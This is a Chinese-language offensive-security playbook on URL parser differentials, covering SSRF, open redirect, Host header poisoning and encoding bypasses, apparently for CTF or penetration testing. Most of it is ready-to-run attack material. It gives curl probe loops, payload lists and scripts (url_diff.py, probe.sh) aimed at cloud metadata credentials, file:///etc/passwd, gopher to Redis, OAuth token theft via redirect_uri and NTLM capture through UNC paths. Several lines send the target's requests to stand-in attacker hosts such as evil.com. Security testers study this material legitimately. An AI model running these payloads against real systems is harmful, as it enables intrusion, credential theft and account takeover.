---
title: URL 解析器差异与解析混淆
categories: ["web"]
topics: ["WHATWG 与 RFC 3986 分歧", "SSRF 解析绕过", "开放重定向", "Host 头混淆", "编码层绕过"]
signals: ["url parse", "%2f", "open redirect", "host header", "ssrf bypass"]
load_when: 存在 SSRF、开放重定向、鉴权中间件按 URL 前缀放行，或需要利用前后端解析器行为不一致时
---

# URL 解析器差异与解析混淆

> **适用版本**：WHATWG URL Standard（现代浏览器与 Node.js `URL` 类）；RFC 3986 严格实现（Java `URI`、Python `urlparse`、Go `net/url`、curl 7.x、PHP `parse_url`）；语言/库版本差异巨大，**每条结论必须实测所用栈**
> **最后更新**：2026-12-06
> **覆盖**：反斜杠、`@`、多斜杠、点段归一、浏览器与 curl 差异、Host 头与绝对 URI、编码层（`%2f`、`%00`、Unicode）绕过
> **参考**：WHATWG URL Standard、RFC 3986、RFC 3987、各语言标准库源码

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：某个安全检查基于**字符串**判断 URL（`url.startswith("https://api.target.com")`、`host = url.split("/")[2]`、正则 `^https://trusted\.com`），而不是解析后比较 host。这类代码在遇到 `@`、`\`、多斜杠时必然与实际请求目标不一致。

第二信号：功能上同时存在"用户提供 URL"与"服务端发起请求"（图片代理、webhook、RSS 抓取、URL 预览、导出 PDF），或"用户提供 next/return/redirect 参数"。

**5 分钟命令清单（bash）**

```bash
# 1. 解析器对照：同一字符串在四方眼中的 host（需本地有 python3 / node / php / java）
u='https://trusted.com@evil.com/'
python3 -c "import urllib.parse as p;print('py   ', repr(p.urlparse(p.unquote('$u')).netloc))"
node   -e "console.log('node ', new URL('$u').host)"
php -r "echo 'php  ', parse_url('$u', PHP_URL_HOST), \"\n\";" 2>/dev/null
curl -s -o /dev/null -w 'curl %{url_effective}\n' --max-time 2 "$u"

# 2. SSRF 探针：让服务端回显它真正请求的主机（用你可控的 DNS/HTTP 日志）
curl -s 'https://target/fetch?url=https://evil.com/ssrf-probe'

# 3. 开放重定向：注意浏览器跳转与 curl -L 的差异
curl -s -o /dev/null -w '%{redirect_url}\n' 'https://target/login?next=//evil.com'

# 4. Host 头注入：直接改 Host 看回显
curl -s -H 'Host: evil.com' 'https://target/' -o /dev/null -w '%{http_code}\n'
curl -s -H 'Host: target.com:80@evil.com' 'https://target/' | head -c 200

# 5. 编码层
for e in '%2f' '%252f' '%5c' '%255c' '%00' '%2e%2e' '%ef%bc%8f'; do
  printf '%-10s ' "$e"
  curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "https://target/login?next=/$e/evil.com"
done
```

| 现象 | 推断 |
|---|---|
| 服务端报错里出现 "Invalid URL" / 异常栈 | 有解析，但可能只校验了一次；找二次解析点 |
| 请求被发到你自己 DNS 日志里出现 | SSRF 存在，进入解析差异利用（**已验证**） |
| `next=//evil.com` 302 到 evil.com | 经典协议相对绕过，前端用 `startsWith('/')` 校验（**已验证**） |
| `next=/\evil.com` 也跳转 | 浏览器把 `\` 当 `/`，但服务端校验器不认 → WHATWG 差异 |
| 改 `Host` 后页面内链接变成 `http://evil.com/...` | 绝对 URL 拼接依赖 Host，存在缓存投毒/密码重置劫持面 |
| 任意畸形 URL 都 400 | 严格解析器（Java `URI` 严格模式）或 WAF 前置 |

## 核心知识点

### WHATWG 与 RFC 3986 的两套世界观

**WHATWG URL**（浏览器、Node.js `URL`、`fetch`、Deno/Bun 的 `URL`）为"用户输入友好"做了大量容错：

- 反斜杠 `\` 在特殊 scheme（http/https/ws/wss/ftp/file）中**等同** `/`：`http:\\evil.com` → `http://evil.com`。
- 制表符/换行（`\t`、`\n`、`\r`）在解析前被**整体剥离**：`http://exa\tmple.com` → `http://example.com`；`java\nscript:` → `javascript:`。
- 允许点段（`..`、`.`）出现在 host 内并被归一化，且支持数字型 IPv4（`0x7f.1`、`0177.0.0.1`、`2130706433`）。
- `@` 前的 userinfo 可包含**任意**字符（含 `/`、`?`、`#` 之外的所有），`https://a/b@evil.com` 的 host 是 `evil.com`（因为 `/` 结束了 authority）。
- 对非 ASCII 做 IDNA/UTS-46 映射，`。`（U+3002）、`．`（U+FF0E）、`｡`（U+FF61）都视作 `.`。

**RFC 3986** 严格实现（Java `URI`、Go `net/url.Parse` 在部分情况、Python `urlsplit` 在多数情况、`curl` 在 `--path-as-is` 关闭时）：

- `\` 不是分隔符，会作为路径字符保留。
- 不剥离控制字符（Java `URI` 直接抛 `URISyntaxException`）。
- 不做 IDNA 映射（需显式 `IDN.toASCII`）。
- 点段归一化只在路径段边界发生，且 `..` 越界时**保留**多余部分（RFC 3986 §5.2.4 有明确算法）。
- `@` 的处理规则明确：最后一个 `@` 之前是 userinfo；若 userinfo 含非法字符则整个 URI 非法（Java 会抛异常）。

**后果**：同一字符串 `https://trusted.com\@evil.com/` 在浏览器里 host=`evil.com`，在某些后端校验器里 host=`trusted.com\@evil.com`（或直接报错）。这就是绕过面。

### 四类混淆原语

**① 反斜杠**
```text
https://trusted.com\@evil.com/     浏览器 → evil.com（\ 变成 /，authority 结束于 \ 后？实测）
```
更可靠的形式：
```text
https://trusted.com\\.evil.com/    WHATWG → host = evil.com（\ 当 /，第二个 // 被折叠）
http:\\evil.com                    部分客户端 → http://evil.com
```
**注意**：不同浏览器在不同版本对 `\` 的处理有细微差别（Chrome 会先把 `\` 换 `/`，Firefox 在部分位置保留），**必须实测目标浏览器**。

**② `@`（userinfo 混淆）**
```text
https://trusted.com@evil.com/          host=evil.com（标准行为，所有解析器一致）
https://evil.com#@trusted.com/         host=evil.com，fragment 里塞 trusted 骗过字符串匹配
https://trusted.com%2f@evil.com/       部分解析器在解码后认为 host 变化
https://evil.com?x=@trusted.com        host=evil.com
```
字符串匹配 `'trusted.com' in url` 会被后两种轻松骗过。

**③ 多斜杠与点段**
```text
https:///evil.com          部分客户端 → https://evil.com（空 host 被补全）
https:////evil.com         同上
https://trusted.com/..%2f..%2f@evil.com
https://trusted.com/./@evil.com
```
点段在 authority 与 path 边界的行为差异是开放重定向的重灾区：`/redirect?to=/..//evil.com`，某些实现先做 `path.normalize()` 得到 `//evil.com`，再当作协议相对 URL 处理。

**④ 编码层**
```text
%2f  %5c   解码后成为路径分隔符（取决于解码时机）
%00        截断（老 PHP/Node C++ 扩展，现代已修）
%252f      双重编码，多数框架只解一层
%ef%bc%8f  全角斜杠，IDNA 映射后可能成为 /
%c0%af     overlong UTF-8 编码的 /（老 IIS Unicode 漏洞）
%E2%80%AE  RTL override，控制显示顺序骗人工审核
```
**关键**：解码发生在哪一层。Nginx 会把 `%2f` 解码成 `/` 用于 location 匹配但 `proxy_pass` 时用原串；Tomcat 默认不解码 `%2f`（`ALLOW_ENCODED_SLASH=false`），但 `%5c` 会解码成 `\` 并可能被当作分隔符；Spring 的 `UrlPathHelper` 在 `decode` 后做匹配。

### host 头与绝对 URI 混淆

**三种取值来源**可能不一致：① 请求行的绝对 URI（`GET http://a.com/x HTTP/1.1`）② `Host:` 头 ③ `X-Forwarded-Host`/`Forwarded`。当反代、应用框架、业务代码各取其一，就产生分歧。

```http
GET http://internal.target.local/admin HTTP/1.1
Host: public.target.com
```
- Nginx 用 `$host`（来自 Host 头或请求行，优先请求行）→ 路由到 `public.target.com` 的 server 块。
- 若配置 `proxy_pass http://backend;` 且未设 `proxy_set_header Host $host`，后端拿到的是请求行里的 `internal.target.local`（或 Host 头，取决于 `proxy_set_header`）。
- 若用 `X-Forwarded-Host` 拼接绝对 URL（密码重置链接、302 跳转、邮件模板），改该头即可劫持。

**绝对 URI 的杀伤面**：
1. **绕过前置鉴权**：`GET http://localhost/admin` 让 WAF/反代的 location 前缀规则失配（规则基于 `/admin`）。
2. **Host 头投毒**：绝对 URI 的 authority 被应用当作"用户访问的域名"用于生成链接。
3. **缓存投毒**：CDN 以 URL 为键，`http://evil.com/static/app.js` 与 `/static/app.js` 可能是同一缓存键（或不同），取决于配置。

### 前后端解析不一致导致的三大漏洞类

| 漏洞类 | 分歧点 | 典型利用 |
|---|---|---|
| SSRF | 校验器解析 host，客户端真正请求时再解析一次 | `https://trusted.com@127.0.0.1/`、`http://127.1/`、DNS rebinding |
| 开放重定向 | 后端校验 `startswith('/')` 或 `startswith('https://trusted.com')`，浏览器按 WHATWG 解析 | `//evil.com`、`/\evil.com`、`https://trusted.com@evil.com` |
| 鉴权绕过 | 中间件按原始路径匹配白名单（`/static/`），框架解码后路由 | `/%2e%2e/admin`、`/static/..;/admin`（Tomcat `;` 参数）、`/admin/..;/` |

**中间件的 `;` 矩阵参数**（Tomcat/Spring 特有）：`/admin/..;/css/x` 中 Tomcat 会把 `;` 后视为路径参数，`getRequestURI()` 保留而 `getServletPath()` 去掉 → 鉴权匹配 `/admin` 前缀失败（因为实际是 `/admin/..;/css/x` 不匹配 `/admin/*`?），路由却到达 `/css/x`。反向构造可绕过。

## 攻击链与解题流程

### Step 1 定位"用户可控 URL"的入口

**目的**：找到服务端发起请求或跳转的参数，为后续解析差异打点。
**命令**：
```bash
# 从 JS/页面里收集参数名
curl -s 'https://target/' | grep -oE '[?&](url|uri|next|return|redirect|callback|target|dest|dest_url|jump|link|img|image|src|feed|webhook|proxy|fetch|host)=' | sort -u
# 常见 API 形态
curl -s -X POST 'https://target/api/preview' -H 'Content-Type: application/json' -d '{"url":"https://example.com"}'
```
**前提**：有可交互功能。
**失败分支**：只有 JSON 参数且需鉴权 → 先用低权账号；参数被签名（`sign=`）→ 转去破坏签名逻辑或找未签名端点。

### Step 2 让服务端自证它请求了哪里

**目的**：区分"校验通过后请求了 evil.com"与"请求被拦"。**这是所有 SSRF 判断的唯一可信方法**。
**命令**：
```bash
# 用 httpbin / 自建 DNS 日志 / interactsh
curl -s 'https://target/api/fetch?url=https://xxxx.oast.pro/' 
# 若能拿到回显，用 httpbin 直接对比
curl -s 'https://target/api/fetch?url=https://httpbin.org/get' | jq '.headers,.url'
```
**前提**：出网可达（外网或内网盲区）。
**失败分支**：完全无回显且无 DNS 日志 → 判定为"盲 SSRF 且出网被禁"，改为内网探测（响应时间差异、错误信息差异），或换协议（`gopher://`、`file://`、`dict://`）。

### Step 3 制造解析分歧

**目的**：让校验器看到的 host 与真正请求的 host 不同。
**命令**：
```bash
base='https://target/api/fetch?url='
enc(){ python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$1"; }
for u in \
  'https://trusted.com@127.0.0.1/' \
  'https://trusted.com\@127.0.0.1/' \
  'http://127.1/' \
  'http://0x7f.0.0.1/' \
  'http://2130706433/' \
  'http://[::1]/' \
  'http://127.0.0.1.nip.io/' \
  'http://trusted.com./' \
  'http://evil.com#@trusted.com/' \
  'http://trusted.com%09@127.0.0.1/' \
; do
  printf '%-42s ' "$u"
  curl -s -m 8 "${base}$(enc "$u")" -o /dev/null -w '%{http_code}\n'
done
```
**前提**：Step 2 确认 SSRF 可用。
**失败分支**：全部 403 → 校验器解析严格（白名单域名 + 重解析），转 DNS rebinding 或重定向链（让 trusted.com 的 302 指向内网，若客户端跟随重定向且不重校验）。

### Step 4 开放重定向：确认浏览器实际去向

**目的**：区分"服务端 302 到 evil"与"服务端返回 200 但前端 `location=` 跳转"（后者同样可利用，但 payload 不同）。
**命令**：
```bash
for n in '//evil.com' '/\evil.com' 'https://target.com@evil.com' 'https:/evil.com' '\\\\evil.com' '/%2f%2fevil.com' '/..//evil.com' 'javascript:alert(1)//' 'data:text/html,<script>alert(1)</script>'; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$n")
  printf '%-40s ' "$n"
  curl -s -o /dev/null -w '%{http_code} -> %{redirect_url}\n' "https://target/login?next=$enc"
done
```
**前提**：存在 `next`/`return` 类参数。
**失败分支**：全部 302 到站内固定页 → 有白名单映射表；改试参数名（`redirect_uri`、`continue`、`url`）与 POST body 位置。

### Step 5 串成利用链

**目的**：把解析差异变成实际危害。常见三条链：
1. **开放重定向 → OAuth token 窃取**：`redirect_uri` 校验用 `startswith`，用 `https://trusted.com.evil.com` 或 `https://trusted.com%2f@evil.com` 通过，code 落到攻击者域。
2. **SSRF → 内网服务 → 元数据**：`http://169.254.169.254/latest/meta-data/iam/security-credentials/`，云上直接拿凭据。
3. **鉴权绕过 → 路径穿越**：`/%2e%2e/admin` 或 `/static/..;/admin` 打到受保护路由。
**命令**（OAuth 场景）：
```bash
curl -s -o /dev/null -w '%{redirect_url}\n' \
 'https://idp/authorize?client_id=x&redirect_uri=https://trusted.com.evil.com/cb&response_type=code'
```
**前提**：Step 4 确认跳转可控。
**失败分支**：IdP 严格比对注册 URI → 转 `redirect_uri` 路径穿越（`https://trusted.com/cb/../../evil`）或参数污染（`redirect_uri=a&redirect_uri=b`）。

## 常见变体与绕过

**1. 数字型与简写 IP**
```text
http://2130706433/        # 127.0.0.1 的十进制
http://0x7f000001/        # 十六进制
http://0177.0.0.1/        # 八进制
http://127.1/             # 短写
http://[::ffff:127.0.0.1]/  # IPv4-mapped
http://①②⑦.⓪.⓪.①/       # 圈号数字，IDNA 后变 127.0.0.1（需实测）
```
多数 SSRF 黑名单只写 `127.0.0.1`/`localhost`，上述全部绕过。**libcurl 与 Go `net/url` 都支持多数形式**。

**2. DNS rebinding**
校验时域名解析到公网 IP（通过校验），请求时 TTL 已过、解析到 `127.0.0.1`。工具：`rebind.it`、自建 `dnschef`。要点是**两次解析的时间窗**，需实测目标是否缓存 DNS。

**3. 重定向跟随**
```
https://target/api/fetch?url=https://trusted.com/redirect?to=http://127.0.0.1/
```
若客户端跟随 302 且不重新校验，直接打到内网。多数语言的 HTTP 客户端默认跟随（`requests` 5 次、`axios` 5 次、`curl -L` 无限）。

**4. Unicode / 全角字符**
```text
http://evil。com          # U+3002 句号，IDNA 映射为 .
http://ｅｖｉｌ.com        # 全角拉丁，IDNA 归一
http://evil．com          # U+FF0E
```
校验器若不做 UTS-46 归一化就会认为"不是 evil.com"，而浏览器/客户端会归一。**需实测两侧实现**。

**5. 编码双重解码**
```
%252f → %2f → /
%255c → %5c → \
%252e%252e%252f → ../
```
只解一次的实现得到字面 `%2f`，解两次的得到 `/`。找"校验前解一次、请求前再解一次"的路径。

**6. 空字节与截断**
```
/admin%00.png      # 老 PHP 5.x / Node 0.10 的 C++ 层截断
/../../etc/passwd%00
```
现代框架基本已修，但**Java 的 `java.io.File` 与部分 native 绑定**仍可能受影响。判定依据是目标运行时的具体版本。

**7. Host 头与绝对 URI 组合**
```http
GET http://attacker.com/ HTTP/1.1
Host: attacker.com
X-Forwarded-Host: attacker.com
X-Forwarded-For: 127.0.0.1
```
用于密码重置链接投毒（`Host` 决定链接域名）、缓存投毒（`X-Forwarded-Host` 进 `Cache-Control` 键）、以及绕过基于 `Host` 的 vhost 路由。

**8. `;` 与 `#` 混淆**
```
/admin;.css           # Tomcat 视为路径参数
/admin%3b.css
/static/..;/admin
```
Nginx 与 Tomcat 对 `;` 的处理不同步时常出绕过。

**9. 大小写与 scheme 混淆**
```
HTTP://evil.com       # scheme 大小写不敏感
hTtPs://evil.com
java%0ascript:alert(1)   # 控制字符剥离后变 javascript:
//evil.com                # 协议相对
```
`javascript:` 与 `data:` 在开放重定向里可升级为 XSS，若跳转由 `location.href = next` 实现（**需实测**是否有 `://` 校验）。

**10. Windows 路径特性**
```
\\evil.com\share       # UNC 路径，在 .NET/Windows 客户端可能触发 SMB 认证泄露
C:\Windows\win.ini
```
SSRF 目标为 Windows 服务时，`\\attacker\share` 可让目标主动发起 SMB 连接，泄露 NTLM hash。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 | 备注 |
|---|---|---|---|
| Python | ≥3.9 | 编码、解析对照 | 必装 |
| Node.js | ≥18 | WHATWG `URL` 对照 | 必装（对照必备） |
| curl | ≥7.68 | 手工探测，`--path-as-is` 必需 | 必装 |
| interactsh-client | ≥1.1 | OOB DNS/HTTP 回调 | 强烈推荐 |
| ffuf | ≥1.5 | payload 字典批量 | 可选 |
| Burp Collaborator | 内置 | OOB | 可选 |
| `dnschef`/`rebind.it` | — | DNS rebinding | 可选 |

### 模板 1：多解析器对照表（python3 + node + curl）

```python
#!/usr/bin/env python3
# url_diff.py — 同一 URL 在 Python/Node/curl 三种解析下的 host 对照
# 用法: python3 url_diff.py urls.txt
import sys, json, subprocess, urllib.parse as up

def py_host(u):
    try:
        p = up.urlsplit(u)
        return p.hostname or p.netloc
    except Exception as e:
        return f"<err:{e}>"

def node_host(u):
    js = "try{console.log(new URL(process.argv[1]).host)}catch(e){console.log('<err>')}"
    r = subprocess.run(["node", "-e", js, u], capture_output=True, text=True, timeout=10)
    return (r.stdout.strip() or r.stderr.strip()[:60])

def curl_eff(u):
    r = subprocess.run(["curl", "-s", "-o", "/dev/null", "-m", "3",
                        "-w", "%{url_effective}", u], capture_output=True, text=True)
    return r.stdout.strip() or "<none>"

for line in open(sys.argv[1]):
    u = line.strip()
    if not u or u.startswith("#"):
        continue
    print(f"{u}")
    print(f"   py   : {py_host(u)}")
    print(f"   node : {node_host(u)}")
    print(f"   curl : {curl_eff(u)}")
```

配套字典（`urls.txt`）：

```text
https://trusted.com@evil.com/
https://trusted.com\@evil.com/
https://trusted.com\\.evil.com/
https:/\/evil.com/
https:////evil.com/
https://evil.com#@trusted.com/
https://trusted.com%2f@evil.com/
http://127.1/
http://0x7f.0.0.1/
http://2130706433/
http://[::ffff:127.0.0.1]/
http://evil%E3%80%82com/
http://ｅｖｉｌ.com/
https://trusted.com/..%2f..%2f@evil.com/
```

### 模板 2：SSRF / 开放重定向 批量探针（bash）

```bash
#!/usr/bin/env bash
# probe.sh — 对单个参数批量投 payload，输出状态码与跳转目标
# 用法: ./probe.sh 'https://target/api/fetch?url=__PAYLOAD__' dnslog.example.com
set -u
TMPL="$1"; LOG="$2"
PAYLOADS=(
  "https://${LOG}/a"
  "https://trusted.com@${LOG}/b"
  "https://trusted.com\\@${LOG}/c"
  "http://${LOG}.trusted.com/d"
  "//${LOG}/e"
  "/\\${LOG}/f"
  "https://${LOG}#@trusted.com"
  "http://127.0.0.1:80/"
  "http://127.1/"
  "http://0x7f000001/"
  "http://2130706433/"
  "http://[::1]/"
  "http://169.254.169.254/latest/meta-data/"
  "file:///etc/passwd"
  "gopher://127.0.0.1:6379/_INFO"
  "dict://127.0.0.1:11211/stats"
)
enc () { python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe='/:?=&%#'))" "$1"; }
for p in "${PAYLOADS[@]}"; do
  url="${TMPL/__PAYLOAD__/$(enc "$p")}"
  res=$(curl -s -m 10 -o /tmp/.pr -w '%{http_code} %{redirect_url} %{size_download}' "$url" 2>/dev/null)
  code=${res%% *}; rest=${res#* }; redirect=${rest%% *}; size=${rest##* }
  printf '%-46s %s  redir=%-30s size=%s\n' "$p" "$code" "${redirect:--}" "$size"
done
echo "--- 检查你的 DNS/HTTP 日志是否有命中: $LOG ---"
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|---|---|---|
| 用 Python `urlparse` 的结果代表浏览器行为 | 本地验证 `urlparse('https:\\evil.com')` 得 `path='\\evil.com'`，以为无漏洞，实际浏览器跳 evil | 必须用 Node/`new URL()` 或真实浏览器复测；Python 走 RFC 分支 |
| 只测一次 `//evil.com` 就下结论 | 服务端 302 到站内固定页，误判"无开放重定向" | 换 payload 族（`/\`、`https:/\`、`%2f%2f`、`\\\\`），且分别测 302 与前端 `location=` 两条路径 |
| 忽略重定向跟随 | 只测了 `url=//evil.com` 返 200，忘了目标客户端会跟随 | 用 interactsh 域名看是否收到请求；`curl -L` 与不带 `-L` 分别测 |
| `%2f` 在 curl 里被归一 | 手工测试通过但服务端没收到编码形式 | 加 `--path-as-is` 保持原样；或直接构造 raw socket/`nc` |
| 混淆"校验域名"与"请求域名" | 只看 payload 能否通过黑名单，不确认最终连接目标 | 必须用 OOB（DNS 日志/回连 IP）确认实际目的地，**这是唯一可信证据** |
| 数字 IP 形式不被支持 | `http://2130706433/` 在某些栈返回 400 | 逐形式实测（Java 支持、Go 部分、Node `http.get` 支持），不要假设全栈一致 |
| `Host` 头被反代覆盖 | 改 Host 无效，误判无 Host 注入 | 同时试 `X-Forwarded-Host`、绝对 URI 请求行、`X-Forwarded-Server`；看响应回显（`<base href>`、链接） |
| 忽略 cookie 域与 `@` 的交互 | 在 URL 里塞 `@` 想改 host，实际只改了 userinfo | 用 `new URL(x).host` 打印确认，不要靠肉眼 |
| 以为 `%00` 还有效 | 现代 PHP 7+/Node 已修，测了不生效但结论写成"可利用" | 明确标注运行时版本；PHP <5.3.4 才受影响 |
| 靶机与生产响应不同 | 本地 302 evil，靶场 400 | 结论区分"已验证环境"与"需实测"，别把靶场结果当通用 |

## 进阶方向

- **IDNA / UTS-46 差异**：`xn--` punycode 与 Unicode 域名的往返转换在 Java `IDN`、Python `idna`、Go `x/net/idna` 之间不一致，特别在 `ß`（→`ss`）、`ς`、零宽字符（ZWJ/ZWNJ）上。可用于绕过域名黑名单，也可做视觉欺骗。
- **URL 解析与模板引擎**：某些 SSTI/邮件模板会把用户 URL 拼进 `href`，浏览器解析时发生的点段归一化（`/a/../..//evil.com`）可在**渲染后**改变跳转目标，绕过渲染前校验。
- **缓存键与实际请求的分离**：CDN 用原始 URL 作键，源站用归一化后的 URL 处理。构造 `/%2e%2e/` 与 `/../` 的差异可在缓存中投毒一条路径。
- **HTTP/2 与 `:authority`**：h2 的 `:authority` 与 `Host` 可并存且不一致，部分服务器取前者、部分取后者。测试工具需 `--http2-prior-knowledge` 并手工改伪头。
- **`file://` 与 UNC 的 Windows 面**：SSRF 到 `\\attacker\share` 触发 NTLM 认证，可用 `responder` 拿 net-NTLMv2 再离线破解或中继。
- **解析器 DoS**：超长点段、嵌套 userinfo、`@` 爆炸会导致部分解析器 O(n²)，可用于拒绝服务或时序侧信道（通过响应时间推断内部路径是否存在）。
- **与路径穿越组合**：`/download?file=../../etc/passwd` 与 URL 编码层结合，`%2e%2e%2f` 在 Tomcat（拒绝 `%2f`）与 Jetty（允许）间表现不同，是判断目标容器的指纹手段。

## 参考来源

1. WHATWG URL Standard — https://url.spec.whatwg.org/（访问于 2026-12-06）
2. RFC 3986: Uniform Resource Identifier (URI): Generic Syntax — https://www.rfc-editor.org/rfc/rfc3986（访问于 2026-12-06）
3. RFC 3987: Internationalized Resource Identifiers (IRIs) — https://www.rfc-editor.org/rfc/rfc3987（访问于 2026-12-06）
4. OWASP WSTG: Testing for SSRF — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery（访问于 2026-12-06）
5. OWASP WSTG: Testing for Open Redirect — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/04-Testing_for_Client-side_URL_Redirect（访问于 2026-12-06）
6. MDN: URL — https://developer.mozilla.org/en-US/docs/Web/API/URL（访问于 2026-12-06）
7. PortSwigger: SSRF — https://portswigger.net/web-security/ssrf（访问于 2026-12-06）
8. Orange Tsai: A New Era of SSRF — Exploiting URL Parser in Trending Programming Languages — https://www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser-In-Trending-Programming-Languages.pdf（访问于 2026-12-06）
9. curl: `--path-as-is` 手册 — https://curl.se/docs/manpage.html（访问于 2026-12-06）
